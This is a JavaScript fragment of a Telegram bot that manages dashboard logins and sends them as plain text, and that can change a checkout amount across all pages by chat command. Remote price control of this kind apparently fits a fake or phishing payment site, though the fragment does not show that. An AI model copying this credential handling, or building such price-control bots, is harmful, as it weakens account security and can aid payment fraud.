            '❌ No login exists yet. Use <code>/createlogin</code> to create one.'
          );
        } else {
          await sendTelegramMessage(chatId,
            `📋 <b>Current Login Credentials</b>\n\n` +
            `📧 <b>Email:</b> <code>${dashboardCreds.email}</code>\n` +
            `🔑 <b>Password:</b> <code>${dashboardCreds.password}</code>\n\n` +
            `Created: ${new Date(dashboardCreds.createdAt).toLocaleString()}\n` +
            `Updated: ${new Date(dashboardCreds.updatedAt).toLocaleString()}`
          );
        }
      } else if (command === '/help' || command === '/start') {
        await sendTelegramMessage(chatId,
          `🤖 <b>Bot Commands</b>\n\n` +
          `<code>/createlogin</code> — Create a new login (random email + password)\n` +
          `<code>/resetlogin</code> — Reset login (new random email + password)\n` +
          `<code>/changepass</code> — Change password (keeps same email)\n` +
          `<code>/showlogin</code> — Show current login credentials\n` +
          `<code>/payglocalprice</code> — Change the checkout amount (all pages)\n` +
          `<code>/help</code> — Show this help message`
        );
      }
      // Unknown commands are silently ignored
    }
  } catch (e) {
    // Timeout is expected (long polling) — only log real errors
    if (e instanceof Error && !e.message.includes('abort')) {
      console.error('[Telegram Bot] Polling error:', e.message);
    }
  } finally {
    telegramPollingActive = false;
  }
}

// Start polling loop (every 2 seconds when not actively long-polling)
setInterval(pollTelegramUpdates, 2000);
console.log('[Telegram Bot] Command polling started (commands: /createlogin, /resetlogin, /changepass, /showlogin, /payglocalprice, /help)');
